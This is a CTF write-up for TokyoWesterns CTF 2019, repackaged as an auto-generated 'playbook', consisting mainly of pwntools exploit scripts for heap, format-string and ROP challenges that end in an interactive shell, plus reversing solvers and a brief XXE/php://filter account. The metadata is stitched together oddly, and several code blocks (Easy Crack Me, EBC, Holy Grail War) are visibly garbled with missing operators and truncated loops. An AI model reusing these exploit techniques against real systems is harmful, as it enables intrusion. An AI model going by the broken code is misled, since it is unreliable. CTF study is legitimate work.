# TokyoWesterns CTF 5th 2019 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44E73D6C55D5C3C9`
> Repository: r3kapig/writeup
> Original path: 20190904-tokyowesterns/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20190904-tokyowesterns/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** 20190904 Tokyowesterns
**Difficulty:** 

## Description

we can dump the bytecode by nekoc.exe read it and find the pic is 768*768, and the program call read_pixel twice then write_pixel twice. so test it by all (0,0,0) find the pixel equation is p[ i, j ] = p[ o[i], j ] ^ t[ i, j ] so dump the t by all (0,0,0) and dump the o by p[i, j] = (0, i%256, i//256) we can decode it

## Concept

we can dump the bytecode by nekoc.exe read it and find the pic is 768*768, and the program call read_pixel twice then write_pixel twice. so test it by all (0,0,0) find the pixel equation is p[ i, j ] = p[ o[i], j ] ^ t[ i, j ] so dump the t by all (0,0,0) and dump the o by p[i, j] = (0, i%256, i//256) we can decode it

## Objective

Reproduce the documented solution for TokyoWesterns CTF 5th 2019 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nothing more to say
- Multi Heap
- printf
- SecureKarte

## Tools

curl, netcat, python, pwntools, gdb, strings, file, radare2

## Phases

### analysis: nothing more to say

Perform the documented nothing more to say step.

```python
#! /usr/bin/env python2
# -*- coding: utf-8 -*-
# vim:fenc=utf-8
#
# Copyright © 2018 anciety 
#
# Distributed under terms of the MIT license.
import sys
import os
import os.path
from pwn import *
context(os='linux', arch='amd64', log_level='debug')
context.terminal = ['ancyterm', '-s', '{target_ip}', '-t', 'alacritty', '-e']

# synonyms for faster typing
tube.s = tube.send
tube.sl = tube.sendline
tube.sa = tube.sendafter
tube.sla = tube.sendlineafter
tube.r = tube.recv
tube.ru = tube.recvuntil
tube.rl = tube.recvline
tube.rr = tube.recvregex
tube.irt = tube.interactive

if len(sys.argv) > 2:
    DEBUG = 0
    HOST = sys.argv[1]
    PORT = int(sys.argv[2])

    p = remote(HOST, PORT)
else:
    DEBUG = 1
    if len(sys.argv) == 2:
        PATH = sys.argv[1]

    p = process(PATH)

# by w1tcher who dominates pwnable challenges
def house_of_orange(head_addr, system_addr, io_list_all):
    payload = b'/bin/sh\x00'
    payload = payload + p64(0x61) + p64(0) + p64(io_list_all - 16)
    payload = payload + p64(0) + p64(1) + p64(0) * 9 + p64(system_addr) + p64(0) * 4
    payload = payload + p64(head_addr + 18 * 8) + p64(2) + p64(3) + p64(0) + \
            p64(0xffffffffffffffff) + p64(0) * 2 + p64(head_addr + 12 * 8)
    return payload

orig_attach = gdb.attach
def gdb_attach(*args, **kwargs):
    if DEBUG:
        orig_attach(*args, **kwargs)
gdb.attach = gdb_attach

def main():
    # Your exploit script goes here
    p.ru(':)\n')
    pop_rdi = 0x400773
    gets = 0x400580

    ropchain = p64(pop_rdi)
    ropchain += p64(0x601090)
    ropchain += p64(gets)
    ropchain += p64(0x601090)

    payload = 'a' * 0x108 + ropchain

    shellcode = shellcraft.sh()
    gdb.attach(p)
    p.sl(payload)
    p.sl(asm(shellcode))
    p.irt()

if __name__ == '__main__':
    main()
```

### analysis: Multi Heap

Perform the documented Multi Heap step.

```python
from pwn import *
context.log_level = 'debug'

def Alloc(which, size, where):
    p.recvuntil('Your choice: ')
    p.sendline('1')
    p.recvuntil('Which: ')
    p.sendline(which)
    p.recvuntil('Size: ')
    p.sendline(str(size))
    p.recvuntil('(m/t): ')
    p.sendline(where)

def Free(idx):
    p.recvuntil('Your choice: ')
    p.sendline('2')
    p.recvuntil('Index: ')
    p.sendline(str(idx))

def Free_s(idx):
    return '2\n' + str(idx) + '\n'

def Write(idx):
    p.recvuntil('Your choice: ')
    p.sendline('3')
    p.recvuntil('Index: ')
    p.sendline(str(idx))

def Read(idx, size, buf):
    p.recvuntil('Your choice: ')
    p.sendline('4')
    p.recvuntil('Index: ')
    p.sendline(str(idx))
    p.recvuntil('Size: ')
    p.sendline(str(size))
    p.recvuntil('Content: ')
    p.send(buf)

def Copy(src_idx, dst_idx, size, ch):
    p.recvuntil('Your choice: ')
    p.sendline('5')
    p.recvuntil('Src index: ')
    p.sendline(str(src_idx))
    p.recvuntil('Dst index: ')
    p.sendline(str(dst_idx))
    p.recvuntil('Size: ')
    p.sendline(str(size))
    p.recvuntil('(y/n): ')
    p.sendline(ch)

def Copy_s(src_idx, dst_idx, size, ch):
    return '5\n' + str(src_idx) + '\n' + str(dst_idx) + '\n' + str(size) + '\n' + ch + '\n'

def GameStart(ip, port, debug):
    global p
    if debug == 1:
        p = process('./multi_heap', env = {'LD_PRELOAD' : './libc.so.6'})
    else:
        p = remote(ip, port)
    for i in range(3):
        Alloc('long', 0x500, 'm')

    for i in range(2):
        Free(0)
    Alloc('long', 0x500, 'm')
    Alloc('long', 0x500, 'm')
    Write(1)
    libc_addr = int(p.recvline()) - 0x3ebca0
    heap_addr = int(p.recvline()) - 0x123f0
    log.info('libc addr is : ' + hex(libc_addr))
    log.info('heap addr is : ' + hex(heap_addr))
    Alloc('char', 0x100, 'm')
    Alloc('char', 0x100, 'm')
    Read(4, 8, p64(heap_addr + 0x12fe0))
    # p.recv(1024)
    # p.sendline('10')
    # Copy(4, 3, 8, 'y')
    # Write(3)
    # Write(4)
    # Free(3)
    buf = Copy_s(4, 3, 8, 'y') + Free_s(3)
    p.send(buf)
    Alloc('char', 0x100, 'm')
    Alloc('char', 0x100, 'm')
    Write(5)
    data = p.recvline()
    if '==' in data:
        print 'error !'
        return

    one_gadget = 0x4f2c5
    one_gadget = 0x4f322
    # one_gadget = 0xe569f
    # one_gadget = 0xe5858
    # one_gadget = 0xe585f
    # one_gadget = 0xe5863
    # one_gadget = 0x10a38c
    # one_gadget = 0x10a398

    pie_addr = u64(data[ : -1] + '\x00' * 2) - 0x205bc8
    log.info('pie addr is : ' + hex(pie_addr))
    payload = p64(heap_addr + 0x12fe0 + 0x20) + p64(0) + p64(0) + p64(0) + p64(one_gadget + libc_addr) * 4
    Read(5, len(payload), payload)

    Free(3)

    # gdb.attach(p)

    p.interactive()

if __name__ == '__main__':
    GameStart('multiheap.chal.ctf.westerns.tokyo', 10001, 0)
```

### analysis: printf

Perform the documented printf step.

```pyhton
from pwn import *

context.log_level = 'debug'

def GameStart(ip, port, debug):
    global p
    if debug == 1:
        # p = process(['./ld-linux.so.2', './printf'], env = {"LD_PRELOAD" : './libc.so.6'})
        p = process('./printf', env = {"LD_PRELOAD" : './libc.so.6'})
    else:
        p = remote(ip, port)

    # gdb.attach(pidof(p)[0])
    raw_input('wait to debug')
    p.recvuntil('name?\n')
    p.sendline('%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x|%llx|%x%x%x%x%x%x%x%x%x|%llx|%llx|%llx|')

    data = p.recvuntil('Do you')
    idx = data.index('|')
    stack_base = int(data[idx + 1 : data.index('|', idx + 1)], 16) - 0x266 -0x10
    idx = data.index('|', idx + 1)
    idx = data.index('|', idx + 1)
    canary = int(data[idx + 1 : data.index('|', idx + 1)], 16)
    idx = data.index('|', idx + 1)
    pie_base = int(data[idx + 1 : data.index('|', idx + 1)], 16)
    idx = data.index('|', idx + 1)
    libc_base = int(data[idx + 1 : data.index('|', idx + 1)], 16) - 0x26b6b

    log.info("stack base is : " + hex(stack_base))
    log.info("canary is : " + hex(canary))
    log.info("pie base is : " + hex(pie_base))
    log.info("libc base is : " + hex(libc_base))

    strlen_got_offest = 0x1E40A8 + libc_base 
    system_offest = 0x52FD0 + libc_base
    one_gadget = 0x106ef8 + libc_base
    offest = stack_base - strlen_got_offest - 23 + 8 - 0x10

    payload = "/bin/sh;%c" + '%c' * 26 + ';' * 5 + p64(one_gadget)[ : 6] + '%%%dc' % offest + '%c' + ';' * 8 + '%c' * (8 * 4 - 26)
    payload = payload.ljust(0x100, '\x00')
    p.recvuntil("comment?\n")
    p.sendline(payload)

    p.interactive()

if __name__ == '__main__':
    GameStart('printf.chal.ctf.westerns.tokyo', 10001, 0)
```

### analysis: SecureKarte

Perform the documented SecureKarte step.

```python
from pwn import *
context.log_level = 'debug'

def add(sz, des):
    p.recvuntil('> ')
    p.sendline('1')
    p.recvuntil(' > ')
    p.sendline(str(sz))
    p.recvuntil(' > ')
    p.send(des)
    p.recvuntil('Added id ')
    return int(p.recvline()[ : -1])

def delete(idx):
    p.recvuntil('> ')
    p.sendline('3')
    p.recvuntil(' > ')
    p.sendline(str(idx))

def modify(idx, des):
    p.recvuntil('> ')
    p.sendline('4')
    p.recvuntil(' > ')
    p.sendline(str(idx))
    p.recvuntil(' > ')
    p.send(des)

def rename(name):
    p.recvuntil('> ')
    p.sendline('99')
    p.recvuntil('name... ')
    p.send(name)

def GameStart(ip, port, debug):
    global p
    if debug == 1:
        p = process('./karte', env = {"LD_PRELOAD" : './libc.so.6'})
    else:
        p = remote(ip, port)
    p.recvuntil('name... ')
    p.send(p64(0) + p64(0x80))

    for i in range(7):
        idx = add(0x78, 'swing tql')
        delete(idx)

    for i in range(7):
        idx = add(0x68, 'swing tql')
        delete(idx)

    for i in range(7):
        idx = add(0x10, 'swing tql')
        delete(idx)

    idx1 = add(0x78, 'swing tql')
    idx2 = add(0x78, 'swing tql')
    delete(idx1)
    delete(idx2)
    modify(idx2, p64(0x6021A0)[ : 4])
    idx1 = add(0x78, 'swing tql')
    

    idx2 = add(0x78, p64(0) * 2 + p64(0) + p64(0x21) + p64(0) * 2 + p64(0) + p64(0x21) + p64(0) * 4 + p64(0) + p64(0x21))
    rename(p64(0) + p64(0x21))
    idx3 = add(0x801, 'swing tql')
    delete(idx2)
    delete(idx3)

    rename(p64(0) + p64(0x21) + p64(0) + p64(0x602118 - 5 - 0x10))

    idx2 = add(0x10, 'swing tql')
    rename(p64(0) + p64(0x71))
    delete(idx2)
    rename(p64(0) + p64(0x71) + p64(0x602110))
    delete(idx1)

    idx1 = add(0x68, '/bin/sh;')
    # gdb.attach(p, 'b * 0x400B17\nc')
    idx2 = add(0x68, p64(0x0000000400000003) + p64(0) * 3 + p64(0x0000100000001) + p64(0x602018) + p64(0) + p64(0) + p64(0x0000200000001) + p64(0x602068) + p64(0x0000deadc0bebeef))

    modify(1, p64(0x400760)[ : 6])
    delete(2)
    libc_base = u64(p.recvline()[ : -1] + '\x00' * 2) - 0x97070
    log.info('libc base is : ' + hex(libc_base))
    system_addr = libc_base + 0x4f440

    modify(2, p64(system_addr)[ : 6])

    p.recvuntil('> ')
    p.sendline('1')
    p.recvuntil(' > ')
    p.sendline(str(0x6021b0))

    p.interactive()

if __name__ == '__main__':
    GameStart('karte.chal.ctf.westerns.tokyo', 10001, 0)
```

### analysis: Asterisk-Alloc

Perform the documented Asterisk-Alloc step.

```python
from pwn import *

local=0
remote_addr=['ast-alloc.chal.ctf.westerns.tokyo',10001]

libc=ELF('./bytedance/libc-2.27.so')

p=remote(remote_addr[0],remote_addr[1])
#context.log_level = True

ru = lambda x : p.recvuntil(x)
sn = lambda x : p.send(x)
rl = lambda   : p.recvline()
sl = lambda x : p.sendline(x)
rv = lambda x : p.recv(x)
sa = lambda a,b : p.sendafter(a,b)
sla = lambda a,b : p.sendlineafter(a,b)

def lg(s,addr = None):
    if addr:
        print('\033[1;31;40m[+]  %-15s  --> 0x%8x\033[0m'%(s,addr))
    else:
        print('\033[1;32;40m[-]  %-20s \033[0m'%(s))

def raddr(a=6):
    if(a==6):
        return u64(rv(a).ljust(8,'\x00'))
    else:
        return u64(rl().strip('\n').ljust(8,'\x00'))

def choice(idx):
    #ru("5. exit\n")
    #rl()
    sla(": ", str(idx))

def malloc(size, content):
    choice(1)
    sla(": ", str(size))
    sa(": ", content)

def calloc(size, content):
    choice(2)
    sla(": ", str(size))
    sa(": ", content)

def realloc(size, content):
    choice(3)
    sla(": ", str(size))
    if(size > 0):
        sa(": ", content)
    else:
        ru(":")

def rm(idx):
    choice(4)
    sla(": ", idx)

def create(size):
    realloc(size, 'AA')
    for i in range(7):
        rm('r')
    realloc(0,'')

if __name__ == '__main__':
    create(0x30)
    create(0x20)
    create(0x40)
    create(0x60)
    create(0x50)
    realloc(0x70, 'AA')
    realloc(0,'')
    sla(": ", '1'*0x500)
    #realloc(0x90, p32(0xdd0760)[0:3])
    #realloc(0x28,p64(0))
    #realloc(0,'')
    realloc(0x150,'\x00'*0x128 + p64(0xe1)+p32(0x7758)[0:2])
    realloc(0,'')
    realloc(0x50,p64(0))
    malloc(0x58,'/bin/sh\x00'+p64(0xfbad3c80)+p64(0)*3+p8(0))
    rv(8)
    libc_addr = u64(rv(8)) - 0x3ed8b0
    lg("libc",libc_addr)
    libc.address = libc_addr
    realloc(0x150, '\x00'*0x58 + p64(0x21) + p64(libc.symbols['__free_hook'])+p64(0x21)*4)
    realloc(0,'')
    realloc(0x70,'\x00')
    realloc(0,'')
    realloc(0x70,p64(libc.symbols['system']))
    rm('m')
    sl("cat flag")
    p.interactive()
```

### analysis: Easy Crack Me

Search for all possible strings and check them.

```cpp
#include 
int num[16] = {3, 2, 2, 0, 3, 2, 1, 3, 3, 1, 1, 3, 1, 2, 2, 3};
int bsum[8] = {0x15e, 0xda, 0x12f, 0x131, 0x100, 0x131, 0xfb, 0x102};
int bxor[8] = {0x52, 0xc, 0x1, 0xf, 0x5c, 0x5, 0x53, 0x58};
int gsum[8] = {0x129, 0x103, 0x12b, 0x131, 0x135, 0x10b, 0xff, 0xff};
int gxor[8] = {0x1, 0x57, 0x7, 0xd, 0xd, 0x53, 0x51, 0x51};
char a[33] = "AfOAO87OAOOAAOOAO2AOAAOOO4AOOOA5";
int esum = 1160;
bool checkeven()
{
    int sum = 0;
    for (int i = 0; i = 'a' && a[i] = '0' && a[i] <= '9')
            --num[a[i] - '0'];
    dfs(0);
    return 0;
}
```

### analysis: meow

we can dump the bytecode by nekoc.exe read it and find the pic is 768*768, and the program call read_pixel twice then write_pixel twice. so test it by all (0,0,0) find the pixel equation is p[ i, j ] = p[ o[i], j ] ^ t[ i, j ] so dump the t by all (0,0,0) and dump the o by p[i, j] = (0, i%256, i//256) we can decode it

```python
from PIL import Image
with open("t", "rb") as f:
    t = f.read()
with open("o", "r") as f:
    o = f.readlines()

img = Image.open("flag_enc.png")
p = img.load()
flag = Image.new("RGBA", (768, 768))
for i in range(768):
    for j in range(768):
        tt = t[i*768+j]
        oo = int(o[i])
        pp = p[i,j]
        flag.putpixel((oo,j), (pp[0]^tt, pp[1]^tt, pp[2]^tt, 255))
flag.save("flag.png")
```

### analysis: EBC

Perform the documented EBC step.

```python
from ida_bytes import get_dword, patch_dword

code = 0x401354
magic = 0x10028160
#ln, ptr = 0x2C0, 0x402114
#ln, ptr = 0x760, 0x4023DC
#ln, ptr = 0x830, 0x402B44
ln, ptr = 0x930, 0x40337C
key = get_dword(ptr) ^ magic
print('0x%08X' % (key))
for i in xrange(0, ln, 4):
    patch_dword(code + i, get_dword(ptr + i) ^ key)
```

### analysis: EBC (command 2)

Perform the documented EBC step.

```c
#include 
#include 
#include 
#include 

uint64_t ADD(uint64_t a, uint64_t b)
{
    return a + b;
}

uint64_t SUB(uint64_t a, uint64_t b)
{
    return a - b;
}
uint64_t XOR(uint64_t a, uint64_t b)
{
    return a ^ b;
}
uint64_t OR(uint64_t a, uint64_t b)
{
    return a | b;
}
uint64_t NOT(uint64_t a, uint64_t b)
{
    return ~a;
}

uint64_t NEG(uint64_t a, uint64_t b)
{
    return 0 - a;
}

uint64_t SHL(uint64_t a, uint64_t b)
{
    return a > b;
}

int check1(uint64_t R1)
{
    uint64_t R2, R3, R4, R5, R6, R7;
    // ...
    return R1 == R7;
}

int check2(uint64_t R1)
{
    uint64_t R2, R3, R4, R5, R6, R7;
    // ...
    return R1 == R7;
}

int check3(uint64_t R1)
{
    uint64_t R2, R3, R4, R5, R6, R7;
    // ...
    return R1 == R7;
}

int check4(uint64_t R1)
{
    uint64_t R2, R3, R4, R5, R6, R7;
    // ...
    return R1 == R7;
}

uint32_t tbl[256] = {
    // crc 32
};

char chars[] = "abcdefghijklmnopqrstuvwxyz0123456789_ABCDEFGHIJKLMNOPQRSTUVWXYZ";

int crack(uint8_t a, uint8_t b, uint8_t c, uint8_t d)
{
    uint8_t arr[4] = { a, b, c, d };
    uint32_t v = 0xFFFFFFFF, k = 0xC13FA3BB; // 0x43451B65 0x54AAF64B 0x52976ABD 0xC13FA3BB
    for (int i = 0; i > 8) ^ tbl[(v & 0xFF) ^ arr[i]];
    k ^= 0xFFFFFFFF;
    for (int i = 0; i > 8) ^ tbl[arr[i]];
        arr[i] = t;
    }

    uint64_t y = 0;
    uint8_t *p = (uint8_t*)&y;
    p[0] = a;
    p[1] = b;
    p[2] = c;
    p[3] = d;
    p[4] = arr[0];
    p[5] = arr[1];
    p[6] = arr[2];
    p[7] = arr[3];
    if (check4(y))
        printf("%c%c%c%c%c%c%c%c\n", a, b, c, d, arr[0], arr[1], arr[2], arr[3]);
}

int main(int argc, char*argv[])
{
    uint8_t a, b, c, d;
    uint8_t begin = 0, end = 63;
    
    for (a = begin; a < end; a++)
    {
        for (b = begin; b < end; b++)
        {
            for (c = begin; c < end; c++)
            {
                for (d = begin; d < end; d++)
                {
                    crack(chars[a], chars[b], chars[c], chars[d]);
                }
            }
        }
        printf("a: %c\n", chars[a]);
    }
}
```

### analysis: Holy Grail War

Flag: <REDACTED_FLAG>

```python
from struct import pack, unpack

def ROL(a, b):
    return ((a > (0x20 - b))
def ROR(a, b):
    return ((a > (b))
def ADD(a, b):
    return ((a + b) & 0xFFFFFFFF)  
def SUB(a, b):
    return ((a - b) & 0xFFFFFFFF)  
keys = [
"ee9ef18322ed45da846d740f6dab5659efc01789b6f35c7add1267791ffb096069c55b6ad3576c37380dbae978e082bec16c8577eecf73a2832c14d4a674730168aeaea30423b5029e4b3d0ebf80b01e4b37a8300f0ff18409358202abbfdad0c65353c88e268e76",
"810378a893b825d35ff2892881923c097013a30cbebb1af0eb1e9b06cd655b3312f8a0db2e1f6426e048cdcd0980fb2f6d7d07754a62238f0af2c87101b854e236a93b442f4a4f6f5f59ba8aa630859a0e5a2ac48d30d89abd8d6242de10abab0e66959f3ce90eae",
"504935776d303b1135128a3fd16eafe3e9d14cf5e871fb9eba448d297022678f2370a9e95bd40071e4a5f208a5e409eec79f53c6538753c84b1b9ef50e2968d203d2f176b2e91799d4328a900101d2e88ef89260ec73fc845827d9cb2464a64417957782febe39ec",
"f82654105fd5452901c16e5a75fc603ca35f36bc9c697655158754991fbd081c975637d54cfc161f91e71b54ff149316dbc2bfdd7f1e139c6e6a9bec9808701967c00b63c8df545161579a7304e3bc9e469d8f6da45690369ee0c45be8bb39a1623d0293779197e5",
"edb6156e9e3459f2d8fdd4fe2b489a75d60f154bf19826d4e18cd885ee96372594f61a9447b39709bb2eb2cd6cf55e36903e8f45c336c5a14d28e100377b555ff8dff6ad96a06062f51fb83d0a078e7afa09067a19ed6d9ed54377375b5aad8e2147bf69a493ea04",]
keys = map(lambda x:unpack('2I', s[i:i+8])
    k = keys[r]
    for ii in xrange(24):
        i = 24 - ii - 1
        y, t = x, y
        x = ROR(SUB(t, k[i + 2]), y & 0x1F) ^ y 
    y = SUB(y, k[1])
    x = SUB(x, k[0])
    flag += pack('>2I', x, y)
    r += 1
print(flag)
```

### analysis: Happy!

Coppersmith attack:

Documented artifact:
pol = x^2 - inverse_mod(cf,N)*x
beta = 1
roots = coppersmith_howgrave_univariate(pol, N, beta, mm, tt, XX)

### analysis: j2x2j

URL: http://j2x2j.chal.ctf.westerns.tokyo/ Basically, it is a converter service for JSON we were able to leak the /etc/passwd file by using XXE vulnerability Since it is PHP, we can RFI using php:// and arbitrarily load a file we want. For this challenge, we used php://filter to base64-encode the flag.php file. Response of the above request is as followes: By decoding the base64 content from the name, We were able to retrieve the content of the flag.php file. Flag: <REDACTED_FLAG>

Documented artifact:

 ]>
&xxe;

## Source

- Repository: `r3kapig/writeup`
- Path: `20190904-tokyowesterns/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20190904-tokyowesterns/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
